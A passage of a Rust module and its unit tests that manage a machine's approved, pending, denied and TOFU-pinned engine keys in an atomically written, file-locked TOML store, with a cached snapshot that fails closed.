//! Approved and pending engines; atomic file writes. Slice S5. High review.
//!
//! One TOML file, [`Paths::approvals`] (0600 in the 0700 home), holds every
//! engine-trust decision of this machine:
//! - `approved`: engine keys allowed to use our link server (clipboard, services);
//! - `pending`: unknown keys that proved they own their key and asked to connect,
//!   with first/last seen time and the name and endpoint id they *claimed*
//!   (capped at [`PENDING_CAP`]; when full, new keys are not recorded);
//! - `denied`: keys the user denied or revoked; rejected and not re-listed as
//!   pending (capped at [`DENIED_CAP`], oldest dropped);
//! - `pinned`: link keys of peers *we* connected to, per Rayfish endpoint id
//!   (trust on first use, like SSH `known_hosts`).
//!
//! Keys are stored in full (`ed25519:…`); users name them by fingerprint
//! (`nest:XXXX-…`, or a unique prefix of at least 8 characters).
//!
//! # Concurrency and cost
//! - Writes: read → modify → write of the whole file, on a blocking thread,
//!   while holding the store's `std::sync::Mutex`. Clones of an
//!   [`ApprovalStore`] share it, so tasks in one process never lose an update
//!   as long as they use clones of one store per file (the engine owns one).
//!   Each write goes to a 0600 temp file and is renamed over the old file, so
//!   a reader (or a crash) sees the old or the new file, never half of one.
//!   Across processes (CLI `approve` while the engine is down, next to a live
//!   handshake in a running engine), [`ApprovalStore::update`] also holds an
//!   exclusive lock on [`Paths::approvals_lock`] (0600, `O_NOFOLLOW`) for the
//!   whole read → modify → write, waiting at most [`LOCK_TIMEOUT`].
//! - Reads: an in-memory snapshot, re-parsed only when the file's
//!   (dev, inode, size, mtime, mode) changes, and replaced directly when this
//!   process writes. Checking it costs one `lstat` and takes no write lock, so
//!   per-request approval checks stay cheap. It fails closed: if the file
//!   changed and cannot be read, the check errors and the request is refused.
//! - An unapproved key that reconnects in a loop causes no write: its pending
//!   entry is stored when new, and its `last_seen` only when the stored value
//!   is older than [`PENDING_REFRESH_SECS`].

use std::fs::Metadata;
#[cfg(unix)]
use std::os::unix::fs::MetadataExt;
#[cfg(windows)]
use std::os::windows::fs::MetadataExt;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{SystemTime, UNIX_EPOCH};

use serde::{Deserialize, Serialize};

use crate::config::Paths;
use crate::error::{NestError, Result};
use crate::identity::{PublicKey, normalize_fingerprint_prefix, private_fs};

/// Most pending requests kept. New unknown keys are dropped while full, so a
/// flood cannot push out requests already listed; `deny` makes room.
pub const PENDING_CAP: usize = 50;
/// Most denied keys remembered; the oldest is forgotten first.
pub const DENIED_CAP: usize = 256;
/// A pending entry's `last_seen` is written at most this often (seconds).
pub const PENDING_REFRESH_SECS: u64 = 60;
/// Largest approvals file we read (hostile or broken files must not eat memory).
pub const MAX_FILE_LEN: u64 = 1024 * 1024;
/// Longest wait for the cross-process approvals lock.
pub const LOCK_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(5);
/// Longest claimed machine name, in bytes.
pub const MAX_NAME_LEN: usize = 64;
/// Longest claimed Rayfish endpoint id, in bytes.
pub const MAX_ENDPOINT_ID_LEN: usize = 128;

/// Who a connecting engine says it is. The key is proven (handshake signature);
/// `name` and `endpoint_id` are only claimed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PeerClaim {
    pub key: PublicKey,
    pub name: String,
    pub endpoint_id: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ApprovedPeer {
    pub key: PublicKey,
    #[serde(default)]
    pub name: String,
    #[serde(default)]
    pub endpoint_id: String,
    /// Unix seconds.
    #[serde(default)]
    pub approved_at: u64,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PendingPeer {
    pub key: PublicKey,
    /// Claimed at first contact; not updated by later attempts.
    #[serde(default)]
    pub name: String,
    #[serde(default)]
    pub endpoint_id: String,
    /// Unix seconds.
    #[serde(default)]
    pub first_seen: u64,
    /// Unix seconds; precise to [`PENDING_REFRESH_SECS`].
    #[serde(default)]
    pub last_seen: u64,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DeniedPeer {
    pub key: PublicKey,
    #[serde(default)]
    pub name: String,
    #[serde(default)]
    pub endpoint_id: String,
    #[serde(default)]
    pub denied_at: u64,
}

/// A link key we pinned for a peer we dial (TOFU).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct PinnedServer {
    pub endpoint_id: String,
    pub key: PublicKey,
    #[serde(default)]
    pub name: String,
    #[serde(default)]
    pub pinned_at: u64,
}

/// The whole file. Unknown future fields are ignored; missing ones default.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Approvals {
    #[serde(default)]
    pub approved: Vec<ApprovedPeer>,
    #[serde(default)]
    pub pending: Vec<PendingPeer>,
    #[serde(default)]
    pub denied: Vec<DeniedPeer>,
    #[serde(default)]
    pub pinned: Vec<PinnedServer>,
}

/// What the link server does with a connecting key.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Admission {
    Approved(Box<ApprovedPeer>),
    /// Unknown key, now listed (or already listed) as pending.
    Pending,
    /// Unknown key, not listed because the pending list is full.
    PendingFull,
    /// Denied or revoked earlier.
    Denied,
}

impl Admission {
    pub fn is_approved(&self) -> bool {
        matches!(self, Admission::Approved(_))
    }
}

impl Approvals {
    pub fn approved_entry(&self, key: &PublicKey) -> Option<&ApprovedPeer> {
        self.approved.iter().find(|p| &p.key == key)
    }

    /// The decision for `claim` when it needs no write; `None` when admitting
    /// it would change the file (new pending entry, or a stale `last_seen`).
    pub fn decide(&self, claim: &PeerClaim, now: u64) -> Option<Admission> {
        if let Some(a) = self.approved_entry(&claim.key) {
            return Some(Admission::Approved(Box::new(a.clone())));
        }
        if self.denied.iter().any(|d| d.key == claim.key) {
            return Some(Admission::Denied);
        }
        match self.pending.iter().find(|p| p.key == claim.key) {
            Some(p) if now.saturating_sub(p.last_seen) < PENDING_REFRESH_SECS => {
                Some(Admission::Pending)
            }
            Some(_) => None,
            None if self.pending.len() >= PENDING_CAP => Some(Admission::PendingFull),
            None => None,
        }
    }

    /// Decide on a key whose signature was verified; records pending.
    /// Returns whether the data changed (new entry or `last_seen` refresh).
    pub fn admit(&mut self, claim: &PeerClaim, now: u64) -> (Admission, bool) {
        if let Some(a) = self.decide(claim, now) {
            return (a, false);
        }
        if let Some(p) = self.pending.iter_mut().find(|p| p.key == claim.key) {
            p.last_seen = now;
            return (Admission::Pending, true);
        }
        self.pending.push(PendingPeer {
            key: claim.key,
            name: clean(&claim.name, MAX_NAME_LEN),
            endpoint_id: clean(&claim.endpoint_id, MAX_ENDPOINT_ID_LEN),
            first_seen: now,
            last_seen: now,
        });
        (Admission::Pending, true)
    }

    /// Find the stored key (approved, pending or denied) whose fingerprint is
    /// or starts with `fingerprint` (≥ 8 characters after `nest:`).
    pub fn resolve(&self, fingerprint: &str) -> Result<PublicKey> {
        let prefix = normalize_fingerprint_prefix(fingerprint)?;
        self.resolve_prefix(&prefix, fingerprint.trim())
    }

    /// `resolve` after normalization; `shown` is what the user typed.
    fn resolve_prefix(&self, prefix: &str, shown: &str) -> Result<PublicKey> {
        let mut found: Vec<PublicKey> = Vec::new();
        let keys = self
            .approved
            .iter()
            .map(|p| p.key)
            .chain(self.pending.iter().map(|p| p.key))
            .chain(self.denied.iter().map(|p| p.key));
        for k in keys {
            if k.matches_fingerprint_prefix(prefix) && !found.contains(&k) {
                found.push(k);
            }
        }
        match found.as_slice() {
            [k] => Ok(*k),
            [] => Err(NestError::UnknownEngine {
                fingerprint: shown.to_owned(),
            }),
            many => Err(NestError::AmbiguousEngine {
                prefix: shown.to_owned(),
                candidates: many.iter().map(PublicKey::fingerprint).collect(),
            }),
        }
    }

    /// Move a pending (or denied) key to approved. `name` overrides the claimed name.
    pub fn approve(
        &mut self,
        key: &PublicKey,
        name: Option<&str>,
        now: u64,
    ) -> Result<ApprovedPeer> {
        if let Some(a) = self.approved_entry(key) {
            return Ok(a.clone());
        }
        let (claimed, endpoint_id) =
            if let Some(i) = self.pending.iter().position(|p| &p.key == key) {
                let p = self.pending.remove(i);
                (p.name, p.endpoint_id)
            } else if let Some(i) = self.denied.iter().position(|d| &d.key == key) {
                let d = self.denied.remove(i);
                (d.name, d.endpoint_id)
            } else {
                return Err(unknown(key));
            };
        let entry = ApprovedPeer {
            key: *key,
            name: name.map_or(claimed, |n| clean(n, MAX_NAME_LEN)),
            endpoint_id,
            approved_at: now,
        };
        self.approved.push(entry.clone());
        Ok(entry)
    }

    /// Refuse a pending key; it stays refused until approved.
    pub fn deny(&mut self, key: &PublicKey, now: u64) -> Result<()> {
        let Some(i) = self.pending.iter().position(|p| &p.key == key) else {
            return Err(if self.approved_entry(key).is_some() {
                NestError::Config(format!(
                    "{} is approved, not pending; use `nestwork revoke`",
                    key.fingerprint()
                ))
            } else if self.denied.iter().any(|d| &d.key == key) {
                NestError::Config(format!("{} is already denied", key.fingerprint()))
            } else {
                unknown(key)
            });
        };
        let p = self.pending.remove(i);
        self.push_denied(p.key, p.name, p.endpoint_id, now);
        Ok(())
    }

    /// Withdraw an approval; the key is rejected from now on.
    pub fn revoke(&mut self, key: &PublicKey, now: u64) -> Result<()> {
        let Some(i) = self.approved.iter().position(|p| &p.key == key) else {
            return Err(if self.pending.iter().any(|p| &p.key == key) {
                NestError::Config(format!(
                    "{} is pending, not approved; use `nestwork deny`",
                    key.fingerprint()
                ))
            } else if self.denied.iter().any(|d| &d.key == key) {
                NestError::Config(format!("{} is already denied", key.fingerprint()))
            } else {
                unknown(key)
            });
        };
        let a = self.approved.remove(i);
        self.push_denied(a.key, a.name, a.endpoint_id, now);
        Ok(())
    }

    fn push_denied(&mut self, key: PublicKey, name: String, endpoint_id: String, now: u64) {
        self.denied.retain(|d| d.key != key);
        while self.denied.len() >= DENIED_CAP {
            self.denied.remove(0);
        }
        self.denied.push(DeniedPeer {
            key,
            name,
            endpoint_id,
            denied_at: now,
        });
    }

    /// TOFU pin of a peer's link key for `endpoint_id`. Returns whether it was
    /// new. A different key for a pinned endpoint is `EngineKeyMismatch`.
    pub fn pin_server(
        &mut self,
        endpoint_id: &str,
        key: &PublicKey,
        name: &str,
        now: u64,
    ) -> Result<bool> {
        match self.pinned.iter().find(|p| p.endpoint_id == endpoint_id) {
            Some(p) if &p.key == key => Ok(false),
            Some(p) => Err(NestError::EngineKeyMismatch {
                peer: peer_label(name, endpoint_id),
                endpoint_id: hint_safe_id(endpoint_id),
                expected: p.key.fingerprint(),
                found: key.fingerprint(),
            }),
            None => {
                self.pinned.push(PinnedServer {
                    endpoint_id: endpoint_id.to_owned(),
                    key: *key,
                    name: clean(name, MAX_NAME_LEN),
                    pinned_at: now,
                });
                Ok(true)
            }
        }
    }

    /// Forget the pinned link key of `endpoint_id` (`trust-reset`).
    pub fn unpin(&mut self, endpoint_id: &str) -> bool {
        let before = self.pinned.len();
        self.pinned.retain(|p| p.endpoint_id != endpoint_id);
        before != self.pinned.len()
    }

    /// Endpoint ids of the pinned link keys `peer` names, matched exactly
    /// like SSH host keys in `trust-reset` (`ssh::hostkeys::matching_ids`).
    pub fn matching_pinned_ids(&self, peer: &str) -> Vec<String> {
        crate::ssh::hostkeys::matching_ids(
            self.pinned
                .iter()
                .map(|p| (p.endpoint_id.as_str(), p.name.as_str())),
            peer,
        )
    }

    /// The pinned link key `peer` names ([`Approvals::matching_pinned_ids`]).
    /// More than one is an error listing their endpoint ids, so a peer named
    /// like the start of another's id never wins silently.
    pub fn find_pinned(&self, peer: &str) -> Result<Option<&PinnedServer>> {
        match self.matching_pinned_ids(peer).as_slice() {
            [] => Ok(None),
            [one] => Ok(self.pinned.iter().find(|p| &p.endpoint_id == one)),
            many => Err(NestError::NoMatch(format!(
                "{:?} matches several pinned engine keys ({}); pass the endpoint id",
                clean(peer, MAX_NAME_LEN),
                many.iter()
                    .map(|id| hint_safe_id(id))
                    .collect::<Vec<_>>()
                    .join(", ")
            ))),
        }
    }
}

fn peer_label(name: &str, endpoint_id: &str) -> String {
    if name.is_empty() {
        endpoint_id.to_owned()
    } else {
        name.to_owned()
    }
}

/// Endpoint id for a pasteable command hint: ASCII alphanumerics only, so a
/// peer-supplied value can never inject shell syntax (REVIEW.md "Checked every time").
fn hint_safe_id(endpoint_id: &str) -> String {
    let safe: String = endpoint_id
        .chars()
        .filter(char::is_ascii_alphanumeric)
        .take(128)
        .collect();
    if safe.is_empty() {
        "<endpoint-id>".to_owned()
    } else {
        safe
    }
}

fn unknown(key: &PublicKey) -> NestError {
    NestError::UnknownEngine {
        fingerprint: key.fingerprint(),
    }
}

/// Drop control, zero-width and bidi characters (the shared list,
/// [`crate::ray::model::is_unsafe_char`]) and cut to `max` bytes on a char
/// boundary.
pub(crate) fn clean(s: &str, max: usize) -> String {
    let mut out = String::new();
    for c in s.chars().filter(|c| !crate::ray::model::is_unsafe_char(*c)) {
        if out.len() + c.len_utf8() > max {
            break;
        }
        out.push(c);
    }
    out
}

fn unix_now() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(0, |d| d.as_secs())
}

type Clock = Arc<dyn Fn() -> u64 + Send + Sync>;

/// What identifies one version of the file without reading it. The atomic
/// write makes a new inode each time; `mode` makes a `chmod` force a re-read
/// (which then refuses an open mode).
#[cfg(unix)]
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct Stamp {
    dev: u64,
    ino: u64,
    len: u64,
    mtime: i64,
    mtime_nsec: i64,
    mode: u32,
}

/// Windows: std has no file index without an open handle, so the stamp is
/// size, last-write time (100 ns units), creation time and attributes. The
/// temp file of each atomic write has its own write time. Limit: two writes
/// of the same size within one clock tick of each other look alike; X-W1
/// (the first slice that runs an engine on Windows) revisits this.
#[cfg(windows)]
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct Stamp {
    len: u64,
    written: u64,
    created: u64,
    attributes: u32,
}

impl Stamp {
    #[cfg(unix)]
    fn of(m: &Metadata) -> Self {
        Self {
            dev: m.dev(),
            ino: m.ino(),
            len: m.len(),
            mtime: m.mtime(),
            mtime_nsec: m.mtime_nsec(),
            mode: m.mode(),
        }
    }

    #[cfg(windows)]
    fn of(m: &Metadata) -> Self {
        Self {
            len: m.len(),
            written: m.last_write_time(),
            created: m.creation_time(),
            attributes: m.file_attributes(),
        }
    }

    /// `None` = no file.
    fn current(path: &Path) -> Result<Option<Self>> {
        match std::fs::symlink_metadata(path) {
            Ok(m) => Ok(Some(Self::of(&m))),
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
            Err(e) => Err(e.into()),
        }
    }
}

struct Cached {
    stamp: Option<Stamp>,
    data: Arc<Approvals>,
}

struct Inner {
    paths: Paths,
    /// Serializes read-modify-write of the file within this process.
    write_lock: Mutex<()>,
    /// Last parsed contents; held only to swap an `Arc`, never across I/O.
    cache: Mutex<Option<Cached>>,
    clock: Clock,
    writes: AtomicU64,
}

impl Inner {
    /// Current contents: the cached parse if the file is unchanged, else re-read.
    /// Blocking (one `lstat`, plus a read on change).
    fn snapshot(&self) -> Result<Arc<Approvals>> {
        let stamp = Stamp::current(&self.paths.approvals())?;
        {
            let c = self.cache.lock().unwrap_or_else(|e| e.into_inner());
            if let Some(c) = c.as_ref()
                && c.stamp == stamp
            {
                return Ok(c.data.clone());
            }
        }
        // The stamp was taken before the read, so the data is at least as new
        // as the stamp; a newer file just causes one more re-read later.
        let data = Arc::new(read_file(&self.paths)?);
        *self.cache.lock().unwrap_or_else(|e| e.into_inner()) = Some(Cached {
            stamp,
            data: data.clone(),
        });
        Ok(data)
    }
}

/// Handle on `approvals.toml`. Cheap to clone; clones share one write lock
/// and one snapshot. Opening touches nothing on disk.
#[derive(Clone)]
pub struct ApprovalStore {
    inner: Arc<Inner>,
}

impl std::fmt::Debug for ApprovalStore {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.debug_struct("ApprovalStore")
            .field("path", &self.path())
            .finish()
    }
}

impl ApprovalStore {
    pub fn new(paths: &Paths) -> Self {
        Self::with_clock(paths, Arc::new(unix_now))
    }

    /// Test hook: a store whose timestamps come from `clock` (unix seconds).
    pub(crate) fn with_clock(paths: &Paths, clock: Clock) -> Self {
        Self {
            inner: Arc::new(Inner {
                paths: paths.clone(),
                write_lock: Mutex::new(()),
                cache: Mutex::new(None),
                clock,
                writes: AtomicU64::new(0),
            }),
        }
    }

    pub fn path(&self) -> PathBuf {
        self.inner.paths.approvals()
    }

    /// How many times this store wrote the file (diagnostics, tests).
    pub fn write_count(&self) -> u64 {
        self.inner.writes.load(Ordering::Relaxed)
    }

    /// Current contents, shared (empty if the file does not exist yet).
    pub async fn snapshot(&self) -> Result<Arc<Approvals>> {
        let inner = self.inner.clone();
        run_blocking(move || inner.snapshot()).await
    }

    /// Current contents (empty if the file does not exist yet).
    pub async fn load(&self) -> Result<Approvals> {
        Ok((*self.snapshot().await?).clone())
    }

    /// The approved entry for `key`, from the snapshot. Errors (fail closed)
    /// if the file changed and cannot be read.
    pub async fn approved(&self, key: &PublicKey) -> Result<Option<ApprovedPeer>> {
        Ok(self.snapshot().await?.approved_entry(key).cloned())
    }

    /// Read → `f` → write, atomically with respect to other users of this
    /// store (shared mutex) and to other processes and stores on the same
    /// file (file lock). The file is written only if `f` returns `Ok((_, true))`.
    pub async fn update<T, F>(&self, f: F) -> Result<T>
    where
        T: Send + 'static,
        F: FnOnce(&mut Approvals, u64) -> Result<(T, bool)> + Send + 'static,
    {
        let inner = self.inner.clone();
        run_blocking(move || {
            let _g = inner.write_lock.lock().unwrap_or_else(|e| e.into_inner());
            // Cross-process: held until this closure returns (after the write).
            private_fs::ensure_private_dir(inner.paths.home())?;
            let lock = private_fs::open_lock_file(&inner.paths.approvals_lock())?;
            private_fs::lock_exclusive(&lock, "the approvals file lock", LOCK_TIMEOUT)?;
            // Under the lock the stamp check sees any write another process made.
            let mut data = (*inner.snapshot()?).clone();
            let (out, changed) = f(&mut data, (inner.clock)())?;
            if changed {
                let meta = write_file(&inner.paths, &data)?;
                inner.writes.fetch_add(1, Ordering::Relaxed);
                // Rename keeps the temp file's dev/ino/len/mtime/mode, so this
                // stamp is the file's, even if another process writes next.
                *inner.cache.lock().unwrap_or_else(|e| e.into_inner()) = Some(Cached {
                    stamp: Some(Stamp::of(&meta)),
                    data: Arc::new(data),
                });
            }
            Ok(out)
        })
        .await
    }

    /// Server side: decide on a verified key, recording it as pending if
    /// unknown. Writes only for a new entry or a `last_seen` older than
    /// [`PENDING_REFRESH_SECS`]; otherwise answers from the snapshot.
    pub async fn admit(&self, claim: PeerClaim) -> Result<Admission> {
        let now = (self.inner.clock)();
        if let Some(a) = self.snapshot().await?.decide(&claim, now) {
            return Ok(a);
        }
        self.update(move |d, now| Ok(d.admit(&claim, now))).await
    }

    /// Approve the pending (or denied) engine named by `fingerprint` (full or
    /// a unique prefix of ≥ 8 characters).
    pub async fn approve(&self, fingerprint: String, name: Option<String>) -> Result<ApprovedPeer> {
        self.update(move |d, now| {
            let key = d.resolve(&fingerprint)?;
            Ok((d.approve(&key, name.as_deref(), now)?, true))
        })
        .await
    }

    pub async fn deny(&self, fingerprint: String) -> Result<()> {
        self.update(move |d, now| {
            let key = d.resolve(&fingerprint)?;
            Ok((d.deny(&key, now)?, true))
        })
        .await
    }

    pub async fn revoke(&self, fingerprint: String) -> Result<()> {
        self.update(move |d, now| {
            let key = d.resolve(&fingerprint)?;
            Ok((d.revoke(&key, now)?, true))
        })
        .await
    }

    /// Client side: pin `key` for `endpoint_id` on first use; refuse a change.
    pub async fn pin_server(
        &self,
        endpoint_id: String,
        key: PublicKey,
        name: String,
    ) -> Result<()> {
        self.update(move |d, now| {
            let new = d.pin_server(&endpoint_id, &key, &name, now)?;
            Ok(((), new))
        })
        .await
    }

    /// Forget the pinned link key of `endpoint_id`.
    pub async fn unpin(&self, endpoint_id: String) -> Result<bool> {
        self.update(move |d, _| {
            let removed = d.unpin(&endpoint_id);
            Ok((removed, removed))
        })
        .await
    }

    /// Forget the pinned link key `peer` names ([`Approvals::find_pinned`]);
    /// `trust-reset` calls this. Returns the removed pin. Changes only the
    /// pin, never the approved list (keyed by engine key): the next link to
    /// that peer pins the key it offers; if that key is already approved it
    /// is trusted at once, otherwise it stays pending until `nestwork approve`.
    ///
    /// Safe while an engine runs on this home: the write holds the file lock,
    /// and the engine re-reads the file when its stamp changes (module docs).
    /// Writes nothing (and creates no home) when nothing matches.
    pub async fn unpin_peer(&self, peer: String) -> Result<Option<PinnedServer>> {
        self.unpin_where(move |d| d.find_pinned(&peer).map(|p| p.cloned()))
            .await
    }

    /// Endpoint ids of the pinned link keys `peer` names
    /// ([`Approvals::matching_pinned_ids`]). Read-only.
    pub async fn matching_pinned_ids(&self, peer: String) -> Result<Vec<String>> {
        Ok(self.snapshot().await?.matching_pinned_ids(&peer))
    }

    /// Like [`ApprovalStore::unpin_peer`], for exactly this endpoint id (no
    /// name or prefix matching).
    pub async fn unpin_endpoint(&self, endpoint_id: String) -> Result<Option<PinnedServer>> {
        self.unpin_where(move |d| {
            Ok(d.pinned
                .iter()
                .find(|p| p.endpoint_id == endpoint_id)
                .cloned())
        })
        .await
    }

    /// Remove the pin `find` picks: checked on the snapshot first (no write,
    /// no home when nothing matches), then again under the file lock.
    async fn unpin_where<F>(&self, find: F) -> Result<Option<PinnedServer>>
    where
        F: Fn(&Approvals) -> Result<Option<PinnedServer>> + Send + 'static,
    {
        if find(&*self.snapshot().await?)?.is_none() {
            return Ok(None);
        }
        self.update(move |d, _| {
            let Some(p) = find(d)? else {
                return Ok((None, false));
            };
            d.unpin(&p.endpoint_id);
            Ok((Some(p), true))
        })
        .await
    }
}

async fn run_blocking<T: Send + 'static>(
    f: impl FnOnce() -> Result<T> + Send + 'static,
) -> Result<T> {
    tokio::task::spawn_blocking(f)
        .await
        .map_err(|e| NestError::Io(std::io::Error::other(format!("approvals task: {e}"))))?
}

fn read_file(paths: &Paths) -> Result<Approvals> {
    let path = paths.approvals();
    // read_private_file checks the home dir (private, not a symlink) too.
    let bytes = match private_fs::read_private_file(&path, MAX_FILE_LEN) {
        Ok(b) => b,
        Err(NestError::NotFound { .. }) => return Ok(Approvals::default()),
        Err(e) => return Err(e),
    };
    let text = std::str::from_utf8(&bytes)
        .map_err(|_| NestError::Config(format!("{} is not UTF-8", path.display())))?;
    // A broken file is an error, never silently treated as empty (that would
    // drop approvals and denials).
    toml::from_str(text)
        .map_err(|e| NestError::Config(format!("cannot read {}: {}", path.display(), e.message())))
}

fn write_file(paths: &Paths, data: &Approvals) -> Result<Metadata> {
    private_fs::ensure_private_dir(paths.home())?;
    let text = toml::to_string(data)
        .map_err(|e| NestError::Config(format!("cannot encode approvals: {e}")))?;
    private_fs::write_private_file_atomic(&paths.approvals(), text.as_bytes())
}

#[cfg(test)]
mod tests {
    #[cfg(unix)]
    use std::os::unix::fs::PermissionsExt;
    use std::sync::atomic::{AtomicU64, Ordering};

    use super::*;
    use crate::identity::Identity;

    fn key() -> PublicKey {
        Identity::generate().unwrap().public_key()
    }

    fn claim(key: PublicKey, name: &str) -> PeerClaim {
        PeerClaim {
            key,
            name: name.into(),
            endpoint_id: format!("ep-{name}"),
        }
    }

    fn store() -> (tempfile::TempDir, ApprovalStore, Arc<AtomicU64>) {
        let tmp = tempfile::tempdir().unwrap();
        let paths = Paths::at(tmp.path().join("nest home")).unwrap();
        let t = Arc::new(AtomicU64::new(1_000));
        let tc = t.clone();
        let s = ApprovalStore::with_clock(&paths, Arc::new(move || tc.load(Ordering::SeqCst)));
        (tmp, s, t)
    }

    #[tokio::test]
    async fn unknown_key_becomes_pending_once() {
        let (_t, s, _) = store();
        let k = key();
        assert_eq!(
            s.admit(claim(k, "laptop")).await.unwrap(),
            Admission::Pending
        );
        let d = s.load().await.unwrap();
        assert_eq!(d.pending.len(), 1);
        assert_eq!(d.pending[0].name, "laptop");
        assert_eq!(d.pending[0].endpoint_id, "ep-laptop");
        assert_eq!(d.pending[0].first_seen, 1_000);
        assert!(d.approved.is_empty());
        #[cfg(unix)]
        {
            let mode = std::fs::metadata(s.path()).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600);
        }
    }

    #[tokio::test]
    async fn repeat_attempts_update_last_seen_without_duplicates() {
        let (_t, s, clock) = store();
        let k = key();
        s.admit(claim(k, "laptop")).await.unwrap();
        clock.store(2_000, Ordering::SeqCst);
        // A repeat with another claimed name does not rename the request.
        s.admit(claim(k, "evil")).await.unwrap();
        clock.store(3_000, Ordering::SeqCst);
        s.admit(claim(k, "laptop")).await.unwrap();
        let d = s.load().await.unwrap();
        assert_eq!(d.pending.len(), 1);
        let p = &d.pending[0];
        assert_eq!((p.first_seen, p.last_seen), (1_000, 3_000));
        assert_eq!(p.name, "laptop");
    }

    #[tokio::test]
    async fn pending_last_seen_is_written_at_most_once_a_minute() {
        let (_t, s, clock) = store();
        let k = key();
        s.admit(claim(k, "laptop")).await.unwrap();
        assert_eq!(s.write_count(), 1);
        for t in [1_001, 1_030, 1_059] {
            clock.store(t, Ordering::SeqCst);
            assert_eq!(
                s.admit(claim(k, "laptop")).await.unwrap(),
                Admission::Pending
            );
        }
        assert_eq!(s.write_count(), 1, "repeats inside 60 s write nothing");
        assert_eq!(s.load().await.unwrap().pending[0].last_seen, 1_000);
        clock.store(1_060, Ordering::SeqCst);
        s.admit(claim(k, "laptop")).await.unwrap();
        assert_eq!(s.write_count(), 2);
        assert_eq!(s.load().await.unwrap().pending[0].last_seen, 1_060);
        // Approved and denied keys, and a full list, never write.
        s.approve(k.fingerprint(), None).await.unwrap();
        let w = s.write_count();
        for _ in 0..10 {
            assert!(s.admit(claim(k, "laptop")).await.unwrap().is_approved());
        }
        assert_eq!(s.write_count(), w);
    }

    #[tokio::test]
    async fn snapshot_follows_changes_made_by_another_store() {
        // Two stores on one file stand in for the engine and the CLI.
        let (_t, engine, _) = store();
        let cli = ApprovalStore::new(&engine.inner.paths);
        let k = key();
        engine.admit(claim(k, "a")).await.unwrap();
        cli.approve(k.fingerprint(), None).await.unwrap();
        assert!(engine.approved(&k).await.unwrap().is_some());
        cli.revoke(k.fingerprint()).await.unwrap();
        assert!(engine.approved(&k).await.unwrap().is_none());
    }

    #[tokio::test]
    async fn snapshot_fails_closed_when_file_turns_unreadable() {
        let (_t, s, _) = store();
        let k = key();
        s.admit(claim(k, "a")).await.unwrap();
        s.approve(k.fingerprint(), None).await.unwrap();
        assert!(s.approved(&k).await.unwrap().is_some());
        #[cfg(unix)]
        {
            std::fs::set_permissions(s.path(), std::fs::Permissions::from_mode(0o644)).unwrap();
            assert!(
                s.approved(&k).await.is_err(),
                "cached answer must not hide a bad file"
            );
            std::fs::set_permissions(s.path(), std::fs::Permissions::from_mode(0o600)).unwrap();
        }
        std::fs::write(s.path(), "approved = 7").unwrap();
        assert!(s.approved(&k).await.is_err());
    }

    #[tokio::test]
    async fn fingerprint_prefix_lookup() {
        let (_t, s, _) = store();
        let k = key();
        s.admit(claim(k, "a")).await.unwrap();
        let fp = k.fingerprint();
        // nest: + 8 chars (with the dash) is enough.
        s.approve(fp[..14].to_lowercase(), None).await.unwrap();
        assert!(s.approved(&k).await.unwrap().is_some());
        assert!(matches!(
            s.revoke(fp[..12].to_owned()).await,
            Err(NestError::Config(m)) if m.contains("at least 8")
        ));
    }

    #[test]
    fn ambiguous_prefix_is_an_error() {
        // Two keys sharing 8 fingerprint chars take ~2^20 tries; the lookup
        // itself does not care about length, so use a 1-char prefix.
        let mut d = Approvals::default();
        let first = key();
        let c = &normalize_fingerprint_prefix(&first.fingerprint()).unwrap()[..1];
        let second = std::iter::repeat_with(key)
            .find(|k| k.matches_fingerprint_prefix(c))
            .unwrap();
        d.admit(&claim(first, "1"), 1);
        d.admit(&claim(second, "2"), 1);
        // The same key in two lists is one match.
        d.denied.push(DeniedPeer {
            key: first,
            name: String::new(),
            endpoint_id: String::new(),
            denied_at: 1,
        });
        let err = d.resolve_prefix(c, c).unwrap_err();
        match &err {
            NestError::AmbiguousEngine { candidates, .. } => {
                assert_eq!(candidates.len(), 2, "{err}");
                assert!(candidates.contains(&first.fingerprint()));
                assert!(candidates.contains(&second.fingerprint()));
            }
            other => panic!("{other:?}"),
        }
        let msg = err.to_string();
        assert!(msg.contains(&first.fingerprint()), "{msg}");
        assert!(msg.contains(&second.fingerprint()), "{msg}");
        assert_eq!(d.resolve(&first.fingerprint()).unwrap(), first);
        assert_eq!(d.resolve(&second.fingerprint()).unwrap(), second);
    }

    #[test]
    fn unknown_fingerprint_message_names_the_fix() {
        let d = Approvals::default();
        let k = key();
        let msg = d.resolve(&k.fingerprint()).unwrap_err().to_string();
        assert!(
            msg.contains("no pending, approved or denied engine"),
            "{msg}"
        );
        assert!(msg.contains("nestwork pending"), "{msg}");
        assert!(msg.contains(&k.fingerprint()), "{msg}");
    }

    #[tokio::test]
    async fn pending_is_capped_at_50() {
        let (_t, s, _) = store();
        let first: Vec<PublicKey> = (0..PENDING_CAP).map(|_| key()).collect();
        for (i, k) in first.iter().enumerate() {
            assert_eq!(
                s.admit(claim(*k, &format!("m{i}"))).await.unwrap(),
                Admission::Pending
            );
        }
        assert_eq!(
            s.admit(claim(key(), "late")).await.unwrap(),
            Admission::PendingFull
        );
        let d = s.load().await.unwrap();
        assert_eq!(d.pending.len(), PENDING_CAP);
        assert!(d.pending.iter().zip(&first).all(|(p, k)| &p.key == k));
        // Denying one makes room.
        s.deny(first[0].fingerprint()).await.unwrap();
        let newcomer = key();
        assert_eq!(
            s.admit(claim(newcomer, "new")).await.unwrap(),
            Admission::Pending
        );
    }

    #[tokio::test]
    async fn approve_deny_revoke_flow() {
        let (_t, s, _) = store();
        let (a, b) = (key(), key());
